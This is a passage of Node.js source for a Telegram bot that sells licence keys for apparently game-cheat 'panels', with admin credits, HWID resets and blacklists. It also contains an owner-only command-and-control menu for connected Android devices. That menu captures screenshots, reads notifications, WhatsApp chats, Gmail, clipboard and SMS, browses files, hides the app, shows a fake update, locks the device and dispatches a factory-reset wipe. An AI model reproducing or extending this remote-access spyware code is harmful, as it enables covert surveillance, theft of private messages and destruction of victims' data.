      const targetId = parseInt(data.slice('adm_keys:'.length), 10);
      const keys = await KeyModel.find({ createdBy: targetId }).sort({ createdAt: -1 }).limit(20);
      if (keys.length === 0) return bot.answerCallbackQuery(query.id, { text: 'No keys', show_alert: true });

      let text = `<b>📋 Recent Keys by <code>${targetId}</code></b>\n\n`;
      keys.forEach((k, i) => {
        const st = buildKeyStatus(k);
        const s = st.isPaused ? '⏸' : (st.expired ? '❌' : '✅');
        const l = deviceLimitLabel(k.deviceLimit);
        text += `${i + 1}. ${s} <code>${k.key}</code>\n   [${k.panel}] ${k.durationLabel || '?'} | ${l}\n`;
      });
      return bot.editMessageText(text, {
        chat_id: chatId, message_id: msgId, parse_mode: 'HTML',
        reply_markup: { inline_keyboard: [[{ text: '⬅️ Back', callback_data: `admview:${targetId}` }]] }
      });
    }

    // ===== REMOVE ADMIN =====
    else if (data.startsWith('adm_remove:')) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      const targetId = parseInt(data.slice('adm_remove:'.length), 10);
      await AdminModel.findOneAndDelete({ userId: targetId });
      await bot.answerCallbackQuery(query.id, { text: 'Admin removed', show_alert: true });
      return bot.editMessageText(`✅ Admin <code>${targetId}</code> removed.`, {
        chat_id: chatId, message_id: msgId, parse_mode: 'HTML',
        reply_markup: { inline_keyboard: [[{ text: '⬅️ Back to Admins', callback_data: 'menu_admins' }]] }
      });
    }

    // ===== ADD NEW ADMIN =====
    else if (data === 'adm_add_start') {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      await bot.answerCallbackQuery(query.id, { text: 'User ID type karo' });
      pendingAdminAdd.set(uid, { step: 'id', replyChatId: chatId });
      return bot.sendMessage(chatId, `<b>➕ Add New Admin</b>\n\nUser ID type karo (numeric):`, {
        parse_mode: 'HTML',
        reply_markup: { inline_keyboard: [[{ text: '❌ Cancel', callback_data: 'menu_admins' }]] }
      });
    }

    // ===== GENERATE KEY - PANEL SELECT =====
    else if (data === 'menu_gen_panel') {
      if (!userIsAdmin) return bot.answerCallbackQuery(query.id, { text: 'Unauthorized', show_alert: true });

      let panels = [];
      if (isOwner) {
        panels = ['DEFAULT', 'PAID_V2', 'NOCTURN'];
      } else {
        const adminData = await AdminModel.findOne({ userId: uid });
        for (const p of ['DEFAULT', 'PAID_V2', 'NOCTURN']) {
          if (adminHasPanel(adminData, p)) panels.push(p);
        }
        if (panels.length === 0) {
          return bot.answerCallbackQuery(query.id, { text: 'No panel access. Contact owner.', show_alert: true });
        }
      }

      const panelButtons = panels.map(p => [{
        text: p === 'DEFAULT' ? '🆓 Free (DEFAULT)' : (p === 'PAID_V2' ? '💎 Paid (PAID_V2)' : '🌙 Nocturn (NOCTURN)'),
        callback_data: `genpanel:${p}`
      }]);
      panelButtons.push([{ text: '⬅️ Back', callback_data: 'menu_main' }]);

      bot.editMessageText(`<b>🔑 GENERATE KEY</b>\n\nPanel select karo:`, {
        chat_id: chatId, message_id: msgId, parse_mode: 'HTML',
        reply_markup: { inline_keyboard: panelButtons }
      });
    }

    // ===== DURATION SELECT =====
    else if (data.startsWith('genpanel:')) {
      if (!userIsAdmin) return bot.answerCallbackQuery(query.id, { text: 'Unauthorized', show_alert: true });
      const selectedPanel = data.slice('genpanel:'.length).toUpperCase();
      if (!VALID_PANELS.includes(selectedPanel)) {
        return bot.answerCallbackQuery(query.id, { text: 'Invalid panel', show_alert: true });
      }

      if (!isOwner) {
        const adminData = await AdminModel.findOne({ userId: uid });
        if (!adminHasPanel(adminData, selectedPanel)) {
          return bot.answerCallbackQuery(query.id, { text: `No ${selectedPanel} access`, show_alert: true });
        }
      }

      const panelIcon = selectedPanel === 'DEFAULT' ? '🆓 Free' : (selectedPanel === 'PAID_V2' ? '💎 Paid' : '🌙 Nocturn');
      bot.editMessageText(
        `<b>🔑 ${panelIcon} — ${selectedPanel}</b>\n\nDuration select karo:`,
        {
          chat_id: chatId, message_id: msgId, parse_mode: 'HTML',
          reply_markup: { inline_keyboard: [
            [{ text: '1 Day', callback_data: `gendur:${selectedPanel}:1d` }, { text: '3 Days', callback_data: `gendur:${selectedPanel}:3d` }],
            [{ text: '7 Days', callback_data: `gendur:${selectedPanel}:7d` }, { text: '15 Days', callback_data: `gendur:${selectedPanel}:15d` }],
            [{ text: '30 Days', callback_data: `gendur:${selectedPanel}:30d` }, { text: '60 Days', callback_data: `gendur:${selectedPanel}:60d` }],
            [{ text: '✏️ Custom Duration', callback_data: `gendur:${selectedPanel}:custom` }],
            [{ text: '⬅️ Back', callback_data: 'menu_gen_panel' }]
          ] }
        }
      );
    }

    // ===== CUSTOM DURATION =====
    else if (data.startsWith('gendur:') && data.endsWith(':custom')) {
      if (!userIsAdmin) return bot.answerCallbackQuery(query.id, { text: 'Unauthorized', show_alert: true });
      const selectedPanel = data.split(':')[1].toUpperCase();
      await bot.answerCallbackQuery(query.id, { text: 'Duration type karo' });
      pendingCustomDuration.set(uid, { panel: selectedPanel, replyChatId: chatId });
      return bot.editMessageText(
        `✏️ <b>${selectedPanel}</b>\n\nDuration type karo chat mein (e.g. <code>12h</code>, <code>7d</code>, <code>30</code>):`,
        {
          chat_id: chatId, message_id: msgId, parse_mode: 'HTML',
          reply_markup: { inline_keyboard: [[{ text: '❌ Cancel', callback_data: `genpanel:${selectedPanel}` }]] }
        }
      );
    }

    // ===== DURATION CLICKED =====
    else if (data.startsWith('gendur:')) {
      if (!userIsAdmin) return bot.answerCallbackQuery(query.id, { text: 'Unauthorized', show_alert: true });
      const parts = data.split(':');
      const selectedPanel = parts[1].toUpperCase();
      const durVal = parts[2];

      const parsed = parseDuration(durVal);
      if (!parsed) return bot.answerCallbackQuery(query.id, { text: 'Invalid duration', show_alert: true });

      const durationLabel = formatDurationLabel(parsed);
      const durationMs = parsed.ms;

      if (!isOwner) {
        const adminData = await AdminModel.findOne({ userId: uid });
        const reqCredits = calculateCredits(durationMs);
        if (!adminData || adminData.credits < reqCredits) {
          return bot.answerCallbackQuery(query.id, { text: `Need ${reqCredits} credits`, show_alert: true });
        }
        if (!adminHasPanel(adminData, selectedPanel)) {
          return bot.answerCallbackQuery(query.id, { text: `No ${selectedPanel} access`, show_alert: true });
        }
      }

      if (isOwner) {
        const reqId = `${uid}_${Date.now()}_${crypto.randomBytes(2).toString('hex')}`;
        pendingGenDevice.set(reqId, {
          userId: uid, replyChatId: chatId,
          durationMs, durationLabel, panel: selectedPanel, customKey: null
        });
        await bot.answerCallbackQuery(query.id, { text: 'Device limit choose karo' });
        await bot.deleteMessage(chatId, msgId).catch(() => {});
        return askOwnerDeviceLimit(chatId, reqId, durationLabel, null, selectedPanel);
      } else {
        await bot.answerCallbackQuery(query.id, { text: 'Generating...' });
        await bot.deleteMessage(chatId, msgId).catch(() => {});
        return issueSingleKeyWithCredits({
          clickerId: uid, replyChatId: chatId,
          durationMs, durationLabel, panel: selectedPanel, customKey: null,
          requestedDeviceLimit: '1', query: null
        });
      }
    }

    // ===== DEVICE LIMIT (OWNER) =====
    else if (data.startsWith('gendev:')) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      const parts = data.split(':');
      const requestedDeviceLimit = parts[1] === 'unlimited' ? 'unlimited' : parts[1];
      const reqId = parts.slice(2).join(':');
      const pending = pendingGenDevice.get(reqId);
      if (!pending) return bot.answerCallbackQuery(query.id, { text: 'Request expire.' });
      if (pending.userId !== uid && !isOwner) {
        return bot.answerCallbackQuery(query.id, { text: 'Sirf requester ke liye.', show_alert: true });
      }
      pendingGenDevice.delete(reqId);
      await bot.answerCallbackQuery(query.id, { text: 'Generating...' });
      await bot.deleteMessage(chatId, msgId).catch(() => {});
      await issueSingleKeyWithCredits({
        clickerId: uid, replyChatId: chatId,
        durationMs: pending.durationMs, durationLabel: pending.durationLabel,
        panel: pending.panel, customKey: pending.customKey || null,
        requestedDeviceLimit, query: null
      });
    }

    // ===== CUSTOM DEVICE LIMIT =====
    else if (data.startsWith('gencustom:')) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      const reqId = data.slice('gencustom:'.length);
      const pending = pendingGenDevice.get(reqId);
      if (!pending) return bot.answerCallbackQuery(query.id, { text: 'Request expire.' });
      await bot.answerCallbackQuery(query.id, { text: 'Custom number type karo' });
      pendingCustomLimit.set(reqId, {
        userId: uid, replyChatId: chatId,
        durationMs: pending.durationMs, durationLabel: pending.durationLabel,
        panel: pending.panel, customKey: pending.customKey || null
      });
      pendingGenDevice.delete(reqId);
      return bot.sendMessage(chatId, '✏️ Device limit number type karo (1-10000):');
    }

    // ===== CANCEL =====
    else if (data.startsWith('gencancel:')) {
      const reqId = data.slice('gencancel:'.length);
      pendingGenDevice.delete(reqId);
      pendingCustomLimit.delete(reqId);
      await bot.answerCallbackQuery(query.id, { text: 'Cancelled' });
      return bot.editMessageText('Key generation cancelled.', { chat_id: chatId, message_id: msgId });
    }

    // ===== DEVICES (OWNER) =====
    else if (data === 'menu_devices') {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      let buttons = [];
      for (let [id, d] of activeDevices) {
        if (Date.now() - d.lastSeen < DEVICE_TIMEOUT_MS) {
          buttons.push([{ text: `${d.brand} ${d.model} (${id.substr(0,6)})`, callback_data: `dev_${id}` }]);
        }
      }
      buttons.push([{ text: '⬅️ Back', callback_data: 'menu_main' }]);
      if (buttons.length === 1) return bot.editMessageText('No devices online.', { chat_id: chatId, message_id: msgId, reply_markup: { inline_keyboard: buttons } });
      bot.editMessageText('Select an online device:', { chat_id: chatId, message_id: msgId, reply_markup: { inline_keyboard: buttons } });
    }
    else if (data.startsWith('dev_')) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      const deviceId = data.slice(4);
      bot.editMessageText(`<b>Device Controls:</b> <code>${deviceId}</code>`, {
        chat_id: chatId, message_id: msgId, parse_mode: 'HTML',
        reply_markup: {
          inline_keyboard: [
            [{ text: 'Screenshot', callback_data: `cmd_screenshot_${deviceId}` }, { text: 'Read Notifs', callback_data: `cmd_notif_${deviceId}` }],
            [{ text: 'WhatsApp (5)', callback_data: `cmd_whatsapp_${deviceId}` }, { text: 'Emails', callback_data: `cmd_gmaildb_${deviceId}` }],
            [{ text: 'Clipboard', callback_data: `cmd_clipboard_${deviceId}` }, { text: 'Read SMS (5)', callback_data: `cmd_sms_${deviceId}` }],
            [{ text: 'File Manager', callback_data: `cmd_ls_${deviceId}_/sdcard/` }],
            [{ text: 'Uninstall App', callback_data: `ask_uninstall_${deviceId}` }, { text: 'Hide App', callback_data: `ask_hide_${deviceId}` }],
            [{ text: 'Fake Update', callback_data: `cmd_fakeupdate:on_${deviceId}` }, { text: 'Lock Device', callback_data: `cmd_lock_${deviceId}` }],
            [{ text: '⬅️ Back to Devices', callback_data: 'menu_devices' }]
          ]
        }
      });
    }
    else if (data.startsWith('cmd_')) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      const parts = data.split('_');
      const action = parts[1];
      const deviceId = parts.slice(2).join('_');
      bot.answerCallbackQuery(query.id, { text: `Running ${action}...` });
      bot.editMessageText(`Executing <b>${action}</b> on <code>${deviceId}</code>...`, { chat_id: chatId, message_id: msgId, parse_mode: 'HTML' });

      try {
        if (action === 'lock') {
           bot.sendMessage(chatId, `Enter unlock key for device using /lock <id> <key>`);
           return;
        }
        const resObj = await c2RunCommand(deviceId, action, 60000);
        const res = resObj.output || '';
        if (action === 'screenshot') {
          if (res === 'ERROR') throw new Error('Screen capture failed');
          await bot.sendPhoto(chatId, Buffer.from(res, 'base64'), { caption: `Screen from ${deviceId}` });
        }
        else if (action === 'notif') {
          if (!res || res.trim() === '') return bot.sendMessage(chatId, 'No recent notifications.');
          let text = '<b>RECENT NOTIFICATIONS</b>\n\n';
          let currentApp = 'System';
          res.split('\n').forEach(l => {
            if (l.includes('android.title=')) currentApp = l.split('android.title=')[1].trim();
            if (l.includes('android.text=') || l.includes('android.bigText=')) {
               let t = l.split('=')[1].trim();
               if (t && t !== 'null') text += `<b>${escapeHTML(currentApp)}</b>\n${escapeHTML(t)}\n\n`;
            }
          });
          bot.sendMessage(chatId, text, { parse_mode: 'HTML' });
        }
        else if (action === 'whatsapp') {
          if (res.includes('encrypted') || res.includes('No sqlite')) throw new Error(res);
          let text = '<b>RECENT WHATSAPP CHATS</b>\n\n';
          res.split('\n').forEach(l => {
            if (!l.trim()) return;
            const p = l.split('|');
            if (p.length >= 3) text += `${escapeHTML(p[0].trim())}\n${escapeHTML(p[1].trim())}\n${escapeHTML(p[2].trim())}\n\n`;
          });
          bot.sendMessage(chatId, text, { parse_mode: 'HTML' });
        }
        else if (action === 'gmaildb') {
          if (res.includes('Failed') || res.includes('No Gmail')) throw new Error(res);
          let text = '<b>RECENT EMAILS</b>\n\n';
          res.split('\n').forEach(l => {
            if (!l.trim()) return;
            const p = l.split('|');
            if (p.length >= 3) text += `<b>From:</b> ${escapeHTML(p[1].trim())}\n<b>Sub:</b> ${escapeHTML(p[0].trim())}\n${escapeHTML(p[2].trim())}\n\n`;
          });
          bot.sendMessage(chatId, text, { parse_mode: 'HTML' });
        }
        else if (action === 'clipboard') {
          bot.sendMessage(chatId, `<b>Clipboard Data:</b>\n\n<code>${escapeHTML(res)}</code>`, { parse_mode: 'HTML' });
        }
        else {
          bot.sendMessage(chatId, `<pre>${escapeHTML(res || '(empty)')}</pre>`, { parse_mode: 'HTML' });
        }
      } catch (e) {
        bot.sendMessage(chatId, `Error: ${escapeHTML(e.message)}`);
      }
    }

    // ===== COMMANDS HELP =====
    else if (data === 'menu_keys') {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
       bot.editMessageText(
         `<b>📋 COMMANDS</b>\n\n` +
         `Keys box se generate karo:\n` +
         `🔑 Generate Key → Panel → Duration\n\n` +
         `Extra commands:\n` +
         `/findkey <text> — search\n` +
         `/checkkey <KEY> — details\n` +
         `/delkey <KEY> — delete\n` +
         `/reset <KEY> — HWID reset\n` +
         `/mykeys — your keys\n` +
         `/mycredits — credits\n` +
         `/bulk — bulk generate\n\n` +
         `<b>Security Commands:</b>\n` +
         `/setversion <ver>\n` +
         `/regcodehash <ver> <hash>\n` +
         `/blacklist <KEY>\n` +
         `/unblacklist <KEY/HWID>\n` +
         `/killsessions [KEY]`,
         {
          chat_id: chatId, message_id: msgId, parse_mode: 'HTML',
          reply_markup: { inline_keyboard: [[{ text: '⬅️ Back', callback_data: 'menu_main' }]] }
        }
      );
    }

    // ===== C2 =====
    if (data.startsWith("c2cancel:")) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only' });
      return bot.answerCallbackQuery(query.id, { text: 'Cancelled' });
    }
    if (data.startsWith("c2reset:")) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only' });
      const deviceId = data.slice('c2reset:'.length);
      await bot.answerCallbackQuery(query.id, { text: 'Wiping...' });
      try {
        await c2RunCommand(deviceId, '__factory_reset__', 30000);
        bot.sendMessage(query.from.id, `Wipe dispatched to ${deviceId}`);
      } catch (e) { bot.sendMessage(query.from.id, `${escapeHTML(e.message)}`); }
    }

    // ===== BULK =====
    if (data.startsWith("bulkdev:")) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: "Sirf Owner.", show_alert: true });
      const parts = data.split(":");
      const deviceLimit = parts[1] === 'unlimited' ? 'unlimited' : '1';
      const reqId = parts.slice(2).join(":");
      const pending = pendingBulkKey.get(reqId);
      if (!pending) return bot.answerCallbackQuery(query.id, { text: "Expired." });
      await bot.answerCallbackQuery(query.id, { text: "Panel choose karo" });
      await bot.sendMessage(pending.replyChatId, `Panel select karo (${deviceLimit === 'unlimited' ? 'Unlimited' : '1'}):`, {
        reply_markup: { inline_keyboard: [[
          { text: "Paid (PAID_V2)", callback_data: `bulkpanel:PAID_V2:${reqId}:${deviceLimit}` },
          { text: "Free (DEFAULT)", callback_data: `bulkpanel:DEFAULT:${reqId}:${deviceLimit}` },
          { text: "Nocturn", callback_data: `bulkpanel:NOCTURN:${reqId}:${deviceLimit}` }
        ]] }
      });
    }
    if (data.startsWith("bulkpanel:")) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: "Sirf Owner.", show_alert: true });
      const parts = data.split(":");
      let selectedPanel = parts[1];
      if (!VALID_PANELS.includes(selectedPanel)) selectedPanel = 'DEFAULT';
      const deviceLimit = parts[3] === 'unlimited' ? 'unlimited' : '1';
      const reqId = parts[2];
      const pending = pendingBulkKey.get(reqId);
      if (!pending) return bot.answerCallbackQuery(query.id, { text: "Expired." });
      pendingBulkKey.delete(reqId);
      await bot.answerCallbackQuery(query.id, { text: `${selectedPanel} bulk shuru...` });
      await runBulkGeneration(query, pending, selectedPanel, deviceLimit);
    }
  } catch (err) {
    console.error("Callback error:", err);
  }
});

// ============================================================
// START HELP (BISKUT)
// ============================================================
bot.onText(/\/start/, async (msg) => {
  const chatId = msg.from.id;
  if (!(await isAdmin(chatId))) return bot.sendMessage(chatId, "Access Denied!");

  let helpText = "🍪 <b>BISKUT KEY GENERATOR</b>\n\n";
  helpText += "🔑 <b>KEY GENERATE:</b>\n";
  helpText += "Type /menu → <b>Generate Key</b>\n";
  helpText += "→ Panel select → Duration select\n";
  helpText += "→ Key copy ke liye ready!\n\n";
  helpText += "📋 <b>EXTRA COMMANDS:</b>\n";
  helpText += "- /findkey [text]\n";
  helpText += "- /checkkey [KEY]\n";
  helpText += "- /delkey [KEY]\n";
  helpText += "- /reset [KEY]\n";
  helpText += "- /mykeys, /mycredits\n\n";
  if (chatId === MAIN_OWNER_ID) {
    helpText += "👑 <b>OWNER:</b>\n";
    helpText += "- /menu → Admin Monitor\n";
    helpText += "- /menu → Offsets Control\n";
    helpText += "- /setversion, /regcodehash\n";
    helpText += "- /blacklist, /unblacklist, /killsessions\n";
    helpText += "- /maintenance on|off|status\n";
    helpText += "- /bulk [count] [duration]\n";
    helpText += "- /systemstats, /allkeys, /broadcast\n";
    helpText += "- /devices, /screenshot, /lock, /unlock\n";
  }
  bot.sendMessage(chatId, helpText, { parse_mode: 'HTML' });
});

// ============================================================
// SECURITY OWNER COMMANDS (from hardened file)
// ============================================================
bot.onText(/\/setversion(?: (.+))?/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  const v = match[1]?.trim();
  if (!v) return bot.sendMessage(msg.from.id, 'Usage: /setversion 1.0.2');
  MIN_CLIENT_VERSION = v;
  bot.sendMessage(msg.from.id, `MIN_CLIENT_VERSION = ${v}`);
});

bot.onText(/\/regcodehash (.+)/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  const parts = match[1].trim().split(/\s+/);
  if (parts.length < 2) return bot.sendMessage(msg.from.id, 'Usage: /regcodehash <ver> <hash>');
  const [version, codeHash] = parts;
  await CodeHashModel.updateMany({}, { $set: { active: false } });
  await CodeHashModel.findOneAndUpdate(
    { version },
    { version, codeHash, offsetsHash: currentOffsetsHash(), active: true },
    { upsert: true, new: true }
  );
  bot.sendMessage(msg.from.id, `Registered codeHash for ${version}`);
});

bot.onText(/\/blacklist (\S+)/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  await blacklistKeyAndHwid(match[1].trim().toUpperCase(), null, 'manual');
  bot.sendMessage(msg.from.id, `Blacklisted ${match[1]}`);
});

bot.onText(/\/unblacklist (\S+)/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  await BlacklistModel.deleteMany({
    $or: [{ key: match[1].trim().toUpperCase() }, { hwid: match[1].trim() }]
  });
  bot.sendMessage(msg.from.id, `Unblacklisted ${match[1]}`);
});

bot.onText(/\/killsessions(?:\s+(\S+))?/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  if (match[1]) {
    await SessionModel.updateMany({ key: match[1].trim().toUpperCase() }, { $set: { revoked: true } });
    bot.sendMessage(msg.from.id, `Killed ${match[1]}`);
  } else {
    await SessionModel.updateMany({}, { $set: { revoked: true } });
    bot.sendMessage(msg.from.id, 'Killed ALL');
  }
});

// ============================================================
// LEGACY COMMANDS
// ============================================================
bot.onText(/\/gen(?: (.+))?/, async (msg, match) => {
  const userId = msg.from.id;
  const replyChatId = msg.chat.id;
  if (!(await isAdmin(userId))) return bot.sendMessage(replyChatId, "Unauthorized!");
  const inputArg = match[1] ? match[1].trim() : "";
  let customKey = "";
  let parsed = null;
  if (inputArg) {
    const parts = inputArg.split(/\s+/);
    if (parts.length === 2) {
      customKey = parts[0].toUpperCase();
      parsed = parseDuration(parts[1]);
      if (!parsed) return bot.sendMessage(replyChatId, "Invalid duration.");
    } else if (parts.length === 1) {
      const attempt = parseDuration(parts[0]);
      if (attempt) parsed = attempt;
      else { customKey = parts[0].toUpperCase(); parsed = parseDuration('30'); }
    }
  } else parsed = parseDuration('30');

  const durationLabel = formatDurationLabel(parsed);
  const durationMs = parsed.ms;
  const requiredCredits = calculateCredits(durationMs);

  if (userId !== MAIN_OWNER_ID) {
    try {
      const adminData = await AdminModel.findOne({ userId });
      if (!adminData || adminData.credits < requiredCredits) return bot.sendMessage(replyChatId, `Insufficient Credits!`);
      if (!adminHasPanel(adminData, 'DEFAULT')) return bot.sendMessage(replyChatId, `No DEFAULT access.`);
    } catch (e) { return bot.sendMessage(replyChatId, "DB error."); }
    return issueSingleKeyWithCredits({ clickerId: userId, replyChatId, durationMs, durationLabel, panel: 'DEFAULT', customKey: customKey || null, requestedDeviceLimit: '1' });
  }

  const reqId = `${userId}_${Date.now()}_${crypto.randomBytes(2).toString('hex')}`;
  pendingGenDevice.set(reqId, { userId, replyChatId, durationMs, durationLabel, panel: 'DEFAULT', customKey: customKey || null, requiredCredits });
  await askOwnerDeviceLimit(replyChatId, reqId, durationLabel, customKey, 'DEFAULT');
});

bot.onText(/\/newkey(?: (.+))?/, async (msg, match) => {
  const userId = msg.from.id;
  const replyChatId = msg.chat.id;
  if (!(await isAdmin(userId))) return bot.sendMessage(replyChatId, "Unauthorized!");
  const parsed = parseDuration(match && match[1] ? match[1] : '30');
  if (!parsed) return bot.sendMessage(replyChatId, "Invalid duration.");
  const durationLabel = formatDurationLabel(parsed);
  const durationMs = parsed.ms;
  const requiredCredits = calculateCredits(durationMs);

  if (userId !== MAIN_OWNER_ID) {
    const adminData = await AdminModel.findOne({ userId });
    if (!adminData || adminData.credits < requiredCredits) return bot.sendMessage(replyChatId, `Insufficient Credits!`);
    if (!adminHasPanel(adminData, 'PAID_V2')) return bot.sendMessage(replyChatId, `No PAID_V2 access.`);
    return issueSingleKeyWithCredits({ clickerId: userId, replyChatId, durationMs, durationLabel, panel: 'PAID_V2', customKey: null, requestedDeviceLimit: '1' });
  }

  const reqId = `${userId}_${Date.now()}_${crypto.randomBytes(2).toString('hex')}`;
  pendingGenDevice.set(reqId, { userId, replyChatId, durationMs, durationLabel, panel: 'PAID_V2', customKey: null });
  await askOwnerDeviceLimit(replyChatId, reqId, durationLabel, null, 'PAID_V2');
});

// ============================================================
// CUSTOM TEXT INPUTS
// ============================================================
bot.onText(/^(\d+)$/, async (msg, match) => {
  const chatId = msg.from.id;
  const text = match[1];
  const isOwner = (chatId === MAIN_OWNER_ID);

  if (isOwner && pendingAdminAdd.has(chatId)) {
    const st = pendingAdminAdd.get(chatId);
    if (st.step === 'id') {
      const targetId = parseInt(text, 10);
      if (!targetId || isNaN(targetId)) return bot.sendMessage(chatId, 'Invalid ID.');
      const existing = await AdminModel.findOne({ userId: targetId });
      if (existing) {
        pendingAdminAdd.delete(chatId);
        return bot.sendMessage(chatId, `⚠️ <code>${targetId}</code> is already an admin.`, {
          parse_mode: 'HTML',
          reply_markup: { inline_keyboard: [[{ text: '⬅️ Back', callback_data: 'menu_admins' }]] }
        });
      }
      st.step = 'credits';
      st.targetId = targetId;
      pendingAdminAdd.set(chatId, st);
      return bot.sendMessage(chatId, `💳 Initial credits type karo for <code>${targetId}</code> (e.g. <code>500</code>):`, {
        parse_mode: 'HTML',
        reply_markup: { inline_keyboard: [[{ text: '❌ Cancel', callback_data: 'menu_admins' }]] }
      });
    }
    if (st.step === 'credits') {
      const credits = parseInt(text, 10) || 0;
      const targetId = st.targetId;
      pendingAdminAdd.delete(chatId);
      try {
        await AdminModel.create({ userId: targetId, credits, panels: ['DEFAULT'] });
        await bot.sendMessage(chatId, `✅ <b>Admin Added!</b>\n\nID: <code>${targetId}</code>\nCredits: ${credits}\nPanels: 🆓 Free (default)\n\nAb panel toggle karke customize karo.`, {
          parse_mode: 'HTML',
          reply_markup: { inline_keyboard: [[{ text: '👤 Review Admin', callback_data: `admview:${targetId}` }, { text: '⬅️ Admins', callback_data: 'menu_admins' }]] }
        });
      } catch (e) {
        await bot.sendMessage(chatId, 'Error: Already admin or DB error.');
      }
      return;
    }
  }

  if (isOwner && pendingAdminCredits.has(chatId)) {
    const st = pendingAdminCredits.get(chatId);
    pendingAdminCredits.delete(chatId);
    const amount = parseInt(text, 10);
    if (!amount || amount < 1) return bot.sendMessage(chatId, 'Invalid amount.');
    const adm = await AdminModel.findOne({ userId: st.adminId });
    if (!adm) return bot.sendMessage(chatId, 'Admin not found.');
    if (st.op === 'add') adm.credits += amount;
    else {
      adm.credits = Math.max(0, adm.credits - amount);
    }
    await adm.save();
    await bot.sendMessage(chatId, `✅ <code>${st.adminId}</code> → <b>${adm.credits}</b> credits`, {
      parse_mode: 'HTML',
      reply_markup: { inline_keyboard: [[{ text: '👤 Review Admin', callback_data: `admview:${st.adminId}` }, { text: '⬅️ Admins', callback_data: 'menu_admins' }]] }
    });
    return;
  }

  let reqId = null;
  for (const [k, v] of pendingCustomLimit) {
    if (v.userId === chatId) { reqId = k; break; }
  }
  if (reqId) {
    const pending = pendingCustomLimit.get(reqId);
    pendingCustomLimit.delete(reqId);
    const n = parseInt(text, 10);
    if (!n || n < 1 || n > 10000) {
      return bot.sendMessage(chatId, "Invalid number. 1 se 10000 ke beech likho.");
    }
    const { durationMs, durationLabel, panel, customKey, replyChatId } = pending;
    return issueSingleKeyWithCredits({
      clickerId: chatId, replyChatId, durationMs, durationLabel,
      panel, customKey, requestedDeviceLimit: String(n), query: null
    });
  }

  const durPending = pendingCustomDuration.get(chatId);
  if (durPending) {
    pendingCustomDuration.delete(chatId);
    const parsed = parseDuration(text);
    if (!parsed) return bot.sendMessage(chatId, 'Invalid duration.');
    const durationLabel = formatDurationLabel(parsed);
    const durationMs = parsed.ms;
    const panel = durPending.panel;

    if (!isOwner) {
      const adminData = await AdminModel.findOne({ userId: chatId });
      const reqCredits = calculateCredits(durationMs);
      if (!adminData || adminData.credits < reqCredits) return bot.sendMessage(chatId, `Need ${reqCredits} credits.`);
      if (!adminHasPanel(adminData, panel)) return bot.sendMessage(chatId, `No ${panel} access.`);
      return issueSingleKeyWithCredits({
        clickerId: chatId, replyChatId: chatId,
        durationMs, durationLabel, panel, customKey: null,
        requestedDeviceLimit: '1'
      });
    }
    const reqId2 = `${chatId}_${Date.now()}_${crypto.randomBytes(2).toString('hex')}`;
    pendingGenDevice.set(reqId2, {
      userId: chatId, replyChatId: chatId,
      durationMs, durationLabel, panel, customKey: null
    });
    return askOwnerDeviceLimit(chatId, reqId2, durationLabel, null, panel);
  }
});

bot.onText(/^(\d+(?:\.\d+)?\s*[smhdw])$/, async (msg, match) => {
  const chatId = msg.from.id;
  const text = match[1].trim();
  const durPending = pendingCustomDuration.get(chatId);
  if (!durPending) return;
  pendingCustomDuration.delete(chatId);

  const parsed = parseDuration(text);
  if (!parsed) return bot.sendMessage(chatId, 'Invalid duration.');
  const durationLabel = formatDurationLabel(parsed);
  const durationMs = parsed.ms;
  const panel = durPending.panel;
  const isOwner = (chatId === MAIN_OWNER_ID);

  if (!isOwner) {
    const adminData = await AdminModel.findOne({ userId: chatId });
    const reqCredits = calculateCredits(durationMs);
    if (!adminData || adminData.credits < reqCredits) return bot.sendMessage(chatId, `Need ${reqCredits} credits.`);
    if (!adminHasPanel(adminData, panel)) return bot.sendMessage(chatId, `No ${panel} access.`);
    return issueSingleKeyWithCredits({
      clickerId: chatId, replyChatId: chatId,
      durationMs, durationLabel, panel, customKey: null,
      requestedDeviceLimit: '1'
    });
  }
  const reqId = `${chatId}_${Date.now()}_${crypto.randomBytes(2).toString('hex')}`;
  pendingGenDevice.set(reqId, {
    userId: chatId, replyChatId: chatId,
    durationMs, durationLabel, panel, customKey: null
  });
  await askOwnerDeviceLimit(chatId, reqId, durationLabel, null, panel);
});

// ============================================================
// KEY GENERATION CORE
// ============================================================
async function issueSingleKeyWithCredits({ clickerId, replyChatId, durationMs, durationLabel, panel, customKey, requestedDeviceLimit, query }) {
  const isOwner = (clickerId === MAIN_OWNER_ID);
  const deviceLimit = parseDeviceLimit(requestedDeviceLimit, isOwner);
  const reqCredits = calculateCredits(durationMs);
  const normalizedPanel = String(panel || 'DEFAULT').toUpperCase();

  if (!isOwner) {
    const adminData = await AdminModel.findOne({ userId: clickerId });
    if (!adminData || adminData.credits < reqCredits) {
      if (query) await bot.answerCallbackQuery(query.id, { text: "Insufficient credits!" });
      return bot.sendMessage(replyChatId, `Need ${reqCredits} credits.`);
    }
    if (!adminHasPanel(adminData, normalizedPanel)) {
      if (query) await bot.answerCallbackQuery(query.id, { text: `No ${normalizedPanel} panel access`, show_alert: true });
      return bot.sendMessage(replyChatId, `You don't have access to generate ${normalizedPanel} keys.\nContact owner.`);
    }
    adminData.credits -= reqCredits;
    adminData.lastActiveAt = serverNow();
    await adminData.save();
  }
  try {
